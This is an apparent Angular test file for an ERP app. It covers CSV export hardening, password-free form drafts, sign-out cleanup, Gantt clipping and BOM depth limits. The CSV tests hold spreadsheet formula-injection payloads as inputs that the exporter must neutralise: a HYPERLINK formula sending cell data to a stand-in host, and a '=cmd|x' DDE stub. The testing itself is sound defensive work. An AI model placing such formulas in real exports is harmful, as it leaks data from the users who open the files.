import { TestBed } from '@angular/core/testing';
import { provideRouter } from '@angular/router';
import { signal } from '@angular/core';
import { BomNode, Me } from '@domain/models';
import { AuthGateway } from '@domain/ports/auth.gateway';
import { BomTree, MAX_BOM_DEPTH } from '@domain/rules/bom-tree';
import { flattenCostLines, rollUpCost } from '@domain/rules/cost-rollup';
import { rollUpProgress } from '@domain/rules/progress';
import { csvField, toCsv } from '@features/warehouse/shared/csv';
import { clipToRange } from '@features/production/gantt/gantt-page';
import { clearAllDrafts, setDraftOwner, withoutSecrets } from '@shared/ui/form-draft/form-draft';
import { END_SESSION_NAVIGATION, SessionStore } from '@application/state/session.store';

const node = (id: string, parentId: string | null, extra: Partial<BomNode> = {}): BomNode => ({
  id,
  projectId: 'p',
  parentId,
  code: id,
  name: id,
  description: '',
  discipline: 'mechanical',
  ownerId: null,
  quantity: 1,
  unit: 'pcs',
  image: null,
  decision: 'make',
  purchaseUnitPrice: null,
  attachments: [],
  materials: [],
  createdAt: '2026-01-01',
  ...extra,
} as BomNode);

/** A single chain root → n1 → … → n{depth}, each bought at 1. */
function chain(depth: number): BomNode[] {
  const nodes = [node('n0', null)];
  for (let i = 1; i <= depth; i++) nodes.push(node(`n${i}`, `n${i - 1}`, { decision: 'buy', purchaseUnitPrice: 1 }));
  return nodes;
}

describe('F1 — CSV export neutralises spreadsheet formulas', () => {
  it.each(['=HYPERLINK("https://x.example/?d="&A3,"x")', '+1+1', '-2+3', '@SUM(A1)', '\t=1', '\r=1'])('prefixes %j with a quote', (value) => {
    expect(csvField(value).startsWith(`"'`)).toBe(true);
  });

  it('keeps plain numbers and signed numeric text as numbers', () => {
    expect(csvField(-12.5)).toBe('-12.5');
    expect(csvField('-12.50')).toBe('"-12.50"');
    expect(csvField(Number.NaN)).toBe('');
  });

  it('quotes text so commas, quotes, CR and LF never split a row', () => {
    expect(csvField('a,"b"\r\nc')).toBe('"a,""b""\r\nc"');
    expect(csvField(null)).toBe('');
    expect(toCsv(['h1', 'h2'], [['=cmd|x', 3]])).toBe(`"h1","h2"\r\n"'=cmd|x",3`);
  });

  it('leaves ordinary Arabic text readable', () => {
    expect(csvField('برغي M8')).toBe('"برغي M8"');
  });
});

describe('F2 — form drafts never keep passwords and are kept per employee', () => {
  beforeEach(() => localStorage.clear());

  it('drops password, secret and token controls at any depth', () => {
    expect(withoutSecrets({ email: 'a@b', password: 'p', nested: [{ apiToken: 't', name: 'n' }] })).toEqual({
      email: 'a@b',
      nested: [{ name: 'n' }],
    });
  });

  it('removes legacy (unscoped) drafts when a session starts, and every draft on sign-out', () => {
    localStorage.setItem('erp101.v2.draft.user:new', JSON.stringify({ value: { password: 'x' }, savedAt: 1 }));
    localStorage.setItem('erp101.theme', 'dark');
    setDraftOwner('u1');
    expect(localStorage.getItem('erp101.v2.draft.user:new')).toBeNull();
    localStorage.setItem('erp101.v3.draft.u1:task:new', '{}');
    clearAllDrafts();
    expect(localStorage.getItem('erp101.v3.draft.u1:task:new')).toBeNull();
    expect(localStorage.getItem('erp101.theme')).toBe('dark');
  });
});

describe('F3 — sign-out leaves nothing of the previous employee', () => {
  const me = { id: 'u1', name: 'A', title: '', mustChangePassword: false } as unknown as Me;
  let left = 0;

  beforeEach(() => {
    left = 0;
    localStorage.clear();
    const gateway = {
      expiredCount: signal(0),
      login: async () => undefined,
      logout: async () => undefined,
      restore: async () => true,
      me: async () => me,
      changePassword: async () => undefined,
      accessToken: () => null,
    };
    TestBed.configureTestingModule({
      providers: [
        provideRouter([]),
        { provide: AuthGateway, useValue: gateway },
        { provide: END_SESSION_NAVIGATION, useValue: () => left++ },
      ],
    });
  });

  it('clears drafts and reloads the page on sign-out', async () => {
    const session = TestBed.inject(SessionStore);
    await session.login('a@b', 'x');
    localStorage.setItem('erp101.v3.draft.u1:task:new', '{}');
    await session.logout();
    expect(session.user()).toBeNull();
    expect(localStorage.getItem('erp101.v3.draft.u1:task:new')).toBeNull();
    expect(left).toBe(1);
  });

  it('reloads on sign-out even when the server call fails', async () => {
    const gateway = TestBed.inject(AuthGateway) as unknown as { logout: () => Promise<void> };
    gateway.logout = async () => {
      throw new Error('offline');
    };
    const session = TestBed.inject(SessionStore);
    await session.login('a@b', 'x');
    await expect(session.logout()).rejects.toThrow('offline');
    expect(left).toBe(1);
  });
});

describe('F4 — Gantt bars are cut to the drawn range', () => {
  it('clips bars before, across and after the window', () => {
    expect(clipToRange(-1_000_000, 2_000_000, 100)).toEqual({ offset: 0, span: 100 });
    expect(clipToRange(10, 5, 100)).toEqual({ offset: 10, span: 5 });
    expect(clipToRange(150, 5, 100)).toEqual({ offset: 100, span: 0 });
    expect(clipToRange(-20, 5, 100)).toEqual({ offset: 0, span: 0 });
  });
});

describe('F5 — BOM walks stop at the depth limit and on loops', () => {
  const context = (tree: BomTree) => ({
    tree,
    operationsByNode: new Map(),
    materials: new Map(),
    workstations: new Map(),
    productionQuantity: 1,
  });

  it('rolls up a chain far deeper than the limit without overflowing the stack', () => {
    const tree = new BomTree(chain(20_000));
    const line = rollUpCost('n0', context(tree));
    expect(flattenCostLines(line).length).toBe(MAX_BOM_DEPTH + 1);
    expect(tree.level('n20000')).toBe(MAX_BOM_DEPTH);
    expect(tree.descendants('n0').length).toBe(MAX_BOM_DEPTH);
    // Progress stops at bought parts by design, so walk a chain of made parts.
    const made = new BomTree(chain(20_000).map((n) => ({ ...n, decision: 'make' as const })));
    const progress = rollUpProgress('n0', { tree: made, operationsByNode: new Map(), purchaseProgressByNode: new Map(), productionQuantity: 1 });
    expect(progress.size).toBe(MAX_BOM_DEPTH + 1);
  });

  it('keeps the normal roll-up of a shallow tree', () => {
    const nodes = [node('r', null), node('a', 'r', { decision: 'buy', purchaseUnitPrice: 5, quantity: 2 }), node('b', 'r', { decision: 'buy', purchaseUnitPrice: 3 })];
    expect(rollUpCost('r', context(new BomTree(nodes))).unitCost).toBe(13);
  });

  it('ends on a parent loop instead of hanging', () => {
    const nodes = [node('x', 'y'), node('y', 'x')];
    const tree = new BomTree(nodes);
    expect(tree.path('x').length).toBe(2);
    expect(tree.descendants('x').map((n) => n.id)).toEqual(['y']);
    expect(flattenCostLines(rollUpCost('x', context(tree))).length).toBe(2);
  });
});
